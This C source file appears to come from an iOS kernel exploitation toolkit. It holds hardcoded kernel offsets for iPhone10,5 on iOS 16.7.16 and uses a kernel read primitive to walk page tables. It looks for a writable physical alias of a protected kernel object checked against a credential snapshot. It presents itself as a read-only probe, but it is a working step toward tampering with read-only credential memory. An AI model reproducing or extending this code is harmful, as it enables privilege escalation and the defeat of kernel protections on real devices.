#include "SwordTranslation.h"

#include <stdarg.h>
#include <stdio.h>
#include <string.h>

// Unslid addresses from kernelcache.release.iphone10 for iOS 16.7.16.
// Keep these target-specific: a matching geometry check is still required at
// runtime before any of them are used.
#define SWORD_KERNEL_PMAP       0xfffffff00715eb98ULL
#define SWORD_PTOV_TABLE        0xfffffff00710b0b8ULL
#define SWORD_GVIRT_BASE        0xfffffff007156368ULL
#define SWORD_GPHYS_BASE        0xfffffff007158170ULL
#define SWORD_GPHYS_SIZE        0xfffffff007158178ULL
#define SWORD_REAL_PHYS_SIZE    0xfffffff00710b178ULL
#define SWORD_LEVEL_INFO        0xfffffff00700cc30ULL

#define SWORD_PTOV_COUNT        8
#define SWORD_LEVEL_COUNT       4
#define SWORD_LEVEL_WORDS       7
#define SWORD_ROOT_LEVEL        1
#define SWORD_LEAF_LEVEL        3
#define SWORD_PA_MASK           0x0000fffffffff000ULL
#define SWORD_PAGE_MASK         0x3fffULL
#define SWORD_PAGE_SIZE         0x4000ULL
#define SWORD_KERNEL_MASK       0xffff000000000000ULL

#define LI_SIZE        0
#define LI_OFFMASK     1
#define LI_SHIFT       2
#define LI_INDEX_MASK  3
#define LI_VALID_MASK  4
#define LI_TYPE_MASK   5
#define LI_TYPE_BLOCK  6

static void translation_report(char *report, size_t report_size,
                               const char *fmt, ...)
{
    if (!report || report_size == 0) return;
    size_t used = 0;
    while (used < report_size - 1 && report[used] != '\0') used++;
    if (used >= report_size - 1) return;
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(report + used, report_size - used, fmt, ap);
    va_end(ap);
}

static int probe_error(char *report, size_t report_size, const char *reason)
{
    translation_report(report, report_size,
                       "READ-ONLY PROBE: %s; no write performed.\n", reason);
    return -1;
}

static int probe_reject(char *report, size_t report_size, const char *reason)
{
    translation_report(report, report_size,
                       "READ-ONLY PROBE: %s; no write performed.\n", reason);
    return 1;
}

static int read_bytes(sword_translation_request_t const *request,
                      uint64_t address, void *buffer, size_t size)
{
    if (!request->read || !buffer || size == 0 ||
        (size - 1) > UINT64_MAX - address) {
        return -1;
    }
    // Some legacy KRW wrappers return success without filling the output on
    // error. Never compare or interpret uninitialized bytes in that case.
    memset(buffer, 0, size);
    return request->read(address, buffer, size, request->read_context);
}

static int read64(sword_translation_request_t const *request,
                  uint64_t address, uint64_t *value)
{
    if (!value) return -1;
    return read_bytes(request, address, value, sizeof(*value));
}

static int slid_address(uint64_t slide, uint64_t unslid, uint64_t *address)
{
    if (!address || unslid > UINT64_MAX - slide) return -1;
    *address = unslid + slide;
    return 0;
}

// This profile is plain arm64. In particular, do not silently apply the
// arm64e signed-pointer mask to these addresses.
static int kernel_pointer(uint64_t value, uint64_t pointer_mask)
{
    return pointer_mask == 0 &&
           (value & SWORD_KERNEL_MASK) == SWORD_KERNEL_MASK;
}

static int add_overflows(uint64_t a, uint64_t b)
{
    return b > UINT64_MAX - a;
}

static int phystokv(sword_translation_result_t const *result,
                    uint64_t pa, uint64_t *va)
{
    if (!va) return -1;
    for (unsigned i = 0; i < result->ptov_count; i++) {
        uint64_t start = result->ptov[i][0];
        uint64_t len = result->ptov[i][2];
        if (pa >= start && pa - start < len) {
            uint64_t offset = pa - start;
            if (add_overflows(result->ptov[i][1], offset)) return -1;
            *va = result->ptov[i][1] + offset;
            return 0;
        }
    }
    if (pa < result->g_phys_base ||
        pa - result->g_phys_base >= result->real_phys_size) {
        return -1;
    }
    uint64_t offset = pa - result->g_phys_base;
    if (add_overflows(result->g_virt_base, offset)) return -1;
    *va = result->g_virt_base + offset;
    return 0;
}

static int direct_vtop(sword_translation_result_t const *result,
                       uint64_t va, uint64_t *pa)
{
    if (!pa) return -1;
    for (unsigned i = 0; i < result->ptov_count; i++) {
        uint64_t start = result->ptov[i][1];
        uint64_t len = result->ptov[i][2];
        if (va >= start && va - start < len) {
            uint64_t offset = va - start;
            if (add_overflows(result->ptov[i][0], offset)) return -1;
            *pa = result->ptov[i][0] + offset;
            return 0;
        }
    }
    if (va < result->g_virt_base ||
        va - result->g_virt_base >= result->g_phys_size) {
        return -1;
    }
    uint64_t offset = va - result->g_virt_base;
    if (add_overflows(result->g_phys_base, offset)) return -1;
    *pa = result->g_phys_base + offset;
    return 0;
}

static int direct_mapping_contains(sword_translation_result_t const *result,
                                   uint64_t va, size_t size)
{
    for (unsigned i = 0; i < result->ptov_count; i++) {
        uint64_t start = result->ptov[i][1];
        uint64_t len = result->ptov[i][2];
        if (va >= start && va - start < len) {
            return len - (va - start) >= (uint64_t)size;
        }
    }
    if (va < result->g_virt_base ||
        va - result->g_virt_base >= result->g_phys_size) {
        return 0;
    }
    return result->g_phys_size - (va - result->g_virt_base) >= (uint64_t)size;
}

static int mapping_contains(uint64_t start, uint64_t size,
                            uint64_t va, size_t length)
{
    if (size == 0 || va < start) return 0;
    uint64_t offset = va - start;
    return offset < size && (uint64_t)length <= size - offset;
}

static int hardware_page_contains(uint64_t va, size_t size)
{
    uint64_t offset = va & SWORD_PAGE_MASK;
    return (uint64_t)size <= SWORD_PAGE_SIZE - offset;
}

static int load_vm(sword_translation_request_t const *request,
                   sword_translation_result_t *result,
                   char *report, size_t report_size)
{
    // struct page_table_level_info has seven uint64_t fields and a 0x38-byte
    // stride. These are the bytes in pmap_table_level_info_16k in this kernel.
    static const uint64_t expected_levels[SWORD_LEVEL_COUNT][SWORD_LEVEL_WORDS] = {
        { 0x0000800000000000ULL, 0x00007fffffffffffULL, 0x2f,
          0x0000800000000000ULL, 0x1, 0x2, 0x0 },
        { 0x0000001000000000ULL, 0x00000fffffffffULL, 0x24,
          0x0000007000000000ULL, 0x1, 0x2, 0x0 },
        { 0x0000000002000000ULL, 0x0000000001ffffffULL, 0x19,
          0x0000000ffe000000ULL, 0x1, 0x2, 0x0 },
        { 0x0000000000004000ULL, 0x0000000000003fffULL, 0xe,
          0x0000000001ffc000ULL, 0x3, 0x2, 0x2 },
    };
    uint64_t level_bytes[SWORD_LEVEL_COUNT * SWORD_LEVEL_WORDS];
    uint64_t address;
    uint64_t pmap_pointer;

    if (slid_address(request->slide, SWORD_LEVEL_INFO, &address) != 0 ||
        read_bytes(request, address, level_bytes, sizeof(level_bytes)) != 0) {
        translation_report(report, report_size,
                           "Translation probe: could not read target page-table geometry.\n");
        return -1;
    }
    if (memcmp(level_bytes, expected_levels, sizeof(expected_levels)) != 0) {
        translation_report(report, report_size,
                           "Translation probe: kernel geometry does not match iPhone10,5/iOS 16.7.16.\n");
        return -1;
    }
    memcpy(result->level_info, level_bytes, sizeof(result->level_info));

    for (unsigned i = 0; i < SWORD_PTOV_COUNT; i++) {
        uint64_t base;
        if (slid_address(request->slide, SWORD_PTOV_TABLE + i * 24, &base) != 0 ||
            read_bytes(request, base, result->ptov[i], sizeof(result->ptov[i])) != 0) {
            translation_report(report, report_size,
                               "Translation probe: could not read ptov_table[%u].\n", i);
            return -1;
        }
        uint64_t len = result->ptov[i][2];
        if (len == 0) break;
        if (add_overflows(result->ptov[i][0], len) ||
            add_overflows(result->ptov[i][1], len) ||
            !kernel_pointer(result->ptov[i][1], request->pointer_mask)) {
            translation_report(report, report_size,
                               "Translation probe: invalid ptov_table[%u] range.\n", i);
            return -1;
        }
        result->ptov_count = i + 1;
    }

    if (slid_address(request->slide, SWORD_GVIRT_BASE, &address) != 0 ||
        read64(request, address, &result->g_virt_base) != 0 ||
        slid_address(request->slide, SWORD_GPHYS_BASE, &address) != 0 ||
        read64(request, address, &result->g_phys_base) != 0 ||
        slid_address(request->slide, SWORD_GPHYS_SIZE, &address) != 0 ||
        read64(request, address, &result->g_phys_size) != 0 ||
        slid_address(request->slide, SWORD_REAL_PHYS_SIZE, &address) != 0 ||
        read64(request, address, &result->real_phys_size) != 0) {
        translation_report(report, report_size,
                           "Translation probe: could not read direct-map bounds.\n");
        return -1;
    }
    if (!kernel_pointer(result->g_virt_base, request->pointer_mask) ||
        result->g_phys_size == 0 || result->real_phys_size == 0 ||
        add_overflows(result->g_phys_base, result->g_phys_size) ||
        add_overflows(result->g_phys_base, result->real_phys_size) ||
        add_overflows(result->g_virt_base, result->g_phys_size)) {
        translation_report(report, report_size,
                           "Translation probe: invalid direct-map bounds.\n");
        return -1;
    }

    if (slid_address(request->slide, SWORD_KERNEL_PMAP, &address) != 0 ||
        read64(request, address, &pmap_pointer) != 0) {
        translation_report(report, report_size,
                           "Translation probe: could not read kernel_pmap.\n");
        return -1;
    }
    result->pmap = pmap_pointer;
    if (!kernel_pointer(result->pmap, request->pointer_mask) ||
        result->pmap > UINT64_MAX - 0x18 ||
        read64(request, result->pmap, &result->pmap_tte) != 0 ||
        read64(request, result->pmap + 8, &result->pmap_ttep) != 0 ||
        read64(request, result->pmap + 0x10, &result->pmap_min) != 0 ||
        read64(request, result->pmap + 0x18, &result->pmap_max) != 0) {
        translation_report(report, report_size,
                           "Translation probe: invalid kernel_pmap.\n");
        return -1;
    }
    if (!kernel_pointer(result->pmap_tte, request->pointer_mask) ||
        result->pmap_min >= result->pmap_max) {
        translation_report(report, report_size,
                           "Translation probe: invalid kernel pmap bounds/root.\n");
        return -1;
    }

    // ttep is the physical root and tte is its kernel virtual alias. Checking
    // both catches a bad pmap pointer before walking any entries.
    uint64_t root_alias = 0;
    if (phystokv(result, result->pmap_ttep, &root_alias) != 0 ||
        root_alias != result->pmap_tte) {
        translation_report(report, report_size,
                           "Translation probe: pmap root physical/virtual aliases disagree.\n");
        return -1;
    }

    result->loaded = 1;
    translation_report(report, report_size,
                       "target VM: pmap=%#llx tte=%#llx ttep=%#llx min=%#llx max=%#llx\n",
                       (unsigned long long)result->pmap,
                       (unsigned long long)result->pmap_tte,
                       (unsigned long long)result->pmap_ttep,
                       (unsigned long long)result->pmap_min,
                       (unsigned long long)result->pmap_max);
    translation_report(report, report_size,
                       "direct map: gVirtBase=%#llx gPhysBase=%#llx gPhysSize=%#llx real_phys_size=%#llx ptov=%u\n",
                       (unsigned long long)result->g_virt_base,
                       (unsigned long long)result->g_phys_base,
                       (unsigned long long)result->g_phys_size,
                       (unsigned long long)result->real_phys_size,
                       result->ptov_count);
    return 0;
}

typedef struct {
    uint64_t pa;
    uint64_t pte;
    uint64_t pte_address;
    uint64_t mapping_start;
    uint64_t mapping_size;
    unsigned level;
} walk_result_t;

static int walk_vm(sword_translation_request_t const *request,
                   sword_translation_result_t const *result,
                   uint64_t va, walk_result_t *walk)
{
    if (!walk || !kernel_pointer(va, request->pointer_mask) ||
        va < result->pmap_min || va >= result->pmap_max) {
        return -1;
    }
    uint64_t table = result->pmap_tte;

    for (unsigned level = SWORD_ROOT_LEVEL; level <= SWORD_LEAF_LEVEL; level++) {
        const uint64_t *info = result->level_info[level];
        uint64_t index = (va & info[LI_INDEX_MASK]) >> info[LI_SHIFT];
        if (index > (UINT64_MAX - table) / 8) return -1;
        uint64_t entry_address = table + index * 8;
        if (!kernel_pointer(entry_address, request->pointer_mask)) return -1;
        uint64_t entry;
        if (read64(request, entry_address, &entry) != 0) return -1;
        if ((entry & info[LI_VALID_MASK]) != info[LI_VALID_MASK]) return -1;

        if ((entry & info[LI_TYPE_MASK]) == info[LI_TYPE_BLOCK]) {
            uint64_t offmask = info[LI_OFFMASK];
            uint64_t mapping_size = info[LI_SIZE];
            if (mapping_size == 0) return -1;
            walk->pa = (entry & SWORD_PA_MASK & ~offmask) | (va & offmask);
            walk->pte = entry;
            walk->pte_address = entry_address;
            walk->mapping_start = va & ~offmask;
            walk->mapping_size = mapping_size;
            walk->level = level;
            return 0;
        }
        if (level == SWORD_LEAF_LEVEL) return -1;

        uint64_t next;
        if (phystokv(result, entry & SWORD_PA_MASK, &next) != 0 ||
            !kernel_pointer(next, request->pointer_mask)) {
            return -1;
        }
        table = next;
    }
    return -1;
}

int sword_translation_probe(const sword_translation_request_t *request,
                            sword_translation_result_t *result,
                            char *report, size_t report_size)
{
    if (result) memset(result, 0, sizeof(*result));
    if (!request || !result || !request->read || !request->expected ||
        request->profile != SWORD_TRANSLATION_PROFILE_IPHONE10_5_16_7_16 ||
        request->pointer_mask != 0 || request->expected_size == 0 ||
        request->expected_size > SWORD_TRANSLATION_MAX_EXPECTED ||
        !kernel_pointer(request->target_va, request->pointer_mask)) {
        if (report && report_size) {
            report[0] = '\0';
            translation_report(report, report_size,
                               "READ-ONLY PROBE: invalid request or target profile; no write performed.\n");
        }
        return -1;
    }
    if (report && report_size) report[0] = '\0';
    if (load_vm(request, result, report, report_size) != 0) {
        return probe_error(report, report_size, "target metadata could not be validated");
    }

    walk_result_t original_walk;
    memset(&original_walk, 0, sizeof(original_walk));
    result->original_walk_ok =
        walk_vm(request, result, request->target_va, &original_walk) == 0;

    uint64_t direct_pa = 0;
    int have_direct = direct_vtop(result, request->target_va, &direct_pa) == 0;
    if (result->original_walk_ok && have_direct &&
        direct_pa != original_walk.pa) {
        return probe_reject(report, report_size,
                            "page walk and direct-map translation disagree");
    }
    if (!result->original_walk_ok && !have_direct) {
        return probe_reject(report, report_size,
                            "no valid VA-to-PA mapping for the target");
    }

    result->target_pa = result->original_walk_ok ? original_walk.pa : direct_pa;
    if (result->target_pa == 0) {
        return probe_reject(report, report_size,
                            "target resolved to the null physical address");
    }
    if (result->original_walk_ok) {
        result->target_pte = original_walk.pte;
        result->target_level = original_walk.level;
    }

    int target_range_ok = result->original_walk_ok
        ? mapping_contains(original_walk.mapping_start,
                           original_walk.mapping_size,
                           request->target_va, request->expected_size)
        : direct_mapping_contains(result, request->target_va,
                                  request->expected_size);
    if (!target_range_ok ||
        !hardware_page_contains(request->target_va, request->expected_size)) {
        return probe_reject(report, report_size,
                            "target read crosses a mapping or hardware page boundary");
    }

    uint8_t actual[SWORD_TRANSLATION_MAX_EXPECTED];
    if (read_bytes(request, request->target_va, actual,
                   request->expected_size) != 0) {
        return probe_error(report, report_size, "target readback failed");
    }
    result->original_readback_ok =
        memcmp(actual, request->expected, request->expected_size) == 0;
    if (!result->original_readback_ok) {
        return probe_reject(report, report_size,
                            "target contents changed since the credential snapshot");
    }

    if (phystokv(result, result->target_pa, &result->target_alias) != 0 ||
        !kernel_pointer(result->target_alias, request->pointer_mask)) {
        return probe_error(report, report_size,
                           "no valid kernel alias for the target physical address");
    }
    result->alias_distinct = result->target_alias != request->target_va;

    walk_result_t alias_walk;
    memset(&alias_walk, 0, sizeof(alias_walk));
    result->alias_walk_ok =
        walk_vm(request, result, result->target_alias, &alias_walk) == 0;
    uint64_t alias_direct_pa = 0;
    int alias_direct_ok =
        direct_vtop(result, result->target_alias, &alias_direct_pa) == 0;
    if ((result->alias_walk_ok && alias_walk.pa != result->target_pa) ||
        (alias_direct_ok && alias_direct_pa != result->target_pa) ||
        (!result->alias_walk_ok && !alias_direct_ok)) {
        return probe_reject(report, report_size,
                            "alias does not translate back to the target physical address");
    }

    int alias_range_ok = result->alias_walk_ok
        ? mapping_contains(alias_walk.mapping_start, alias_walk.mapping_size,
                           result->target_alias, request->expected_size)
        : direct_mapping_contains(result, result->target_alias,
                                  request->expected_size);
    if (!alias_range_ok ||
        !hardware_page_contains(result->target_alias, request->expected_size)) {
        return probe_reject(report, report_size,
                            "alias read crosses a mapping or hardware page boundary");
    }
    result->alias_mapping_ok = 1;

    if (read_bytes(request, result->target_alias, actual,
                   request->expected_size) != 0) {
        return probe_error(report, report_size, "alias readback failed");
    }
    result->alias_readback_ok =
        memcmp(actual, request->expected, request->expected_size) == 0;
    if (!result->alias_readback_ok) {
        return probe_reject(report, report_size,
                            "alias contents differ from the original object");
    }

    if (result->alias_walk_ok) {
        result->alias_pte = alias_walk.pte;
        result->alias_level = alias_walk.level;
        // AP[2:1] = 00 or 01 is writable at EL1; bit 7 clear is therefore
        // necessary, and requiring an L3 leaf keeps this candidate conservative.
        result->alias_ap_writable = alias_walk.level == SWORD_LEAF_LEVEL &&
                                    (alias_walk.pte & 0x80) == 0;
    }

    result->write_candidate = result->original_walk_ok &&
                              result->original_readback_ok &&
                              result->alias_mapping_ok &&
                              result->alias_walk_ok &&
                              result->alias_readback_ok &&
                              result->alias_distinct &&
                              result->alias_ap_writable;

    translation_report(report, report_size,
                       "translation: va=%#llx pa=%#llx alias=%#llx original_pte=%#llx alias_pte=%#llx\n",
                       (unsigned long long)request->target_va,
                       (unsigned long long)result->target_pa,
                       (unsigned long long)result->target_alias,
                       (unsigned long long)result->target_pte,
                       (unsigned long long)result->alias_pte);
    translation_report(report, report_size,
                       "readback: original=%s alias=%s; walks: original=%s alias=%s; "
                       "levels: original=%u alias=%u; distinct=%s; alias_AP=%u writable=%s\n",
                       result->original_readback_ok ? "match" : "mismatch",
                       result->alias_readback_ok ? "match" : "mismatch",
                       result->original_walk_ok ? "yes" : "no",
                       result->alias_walk_ok ? "yes" : "no",
                       result->target_level, result->alias_level,
                       result->alias_distinct ? "yes" : "no",
                       (unsigned)((result->alias_pte >> 6) & 3),
                       result->alias_ap_writable ? "yes" : "no");
    if (result->write_candidate) {
        translation_report(report, report_size,
                           "READ-ONLY PROBE: alias passed read-only safety checks; "
                           "write_candidate is diagnostic only; no write or RO-zone update performed.\n");
        return 0;
    }
    if (!result->original_walk_ok) {
        return probe_reject(report, report_size,
                            "original target has no validated page-table walk");
    }
    if (!result->alias_walk_ok) {
        return probe_reject(report, report_size,
                            "alias has no validated page-table walk");
    }
    if (!result->alias_distinct) {
        return probe_reject(report, report_size,
                            "alias is not distinct from the target");
    }
    if (result->alias_level != SWORD_LEAF_LEVEL) {
        return probe_reject(report, report_size,
                            "alias is not an L3 leaf mapping");
    }
    if (!result->alias_ap_writable) {
        return probe_reject(report, report_size,
                            "alias AP bits are not writable at EL1");
    }
    return probe_reject(report, report_size,
                        "alias failed final safety checks");
}
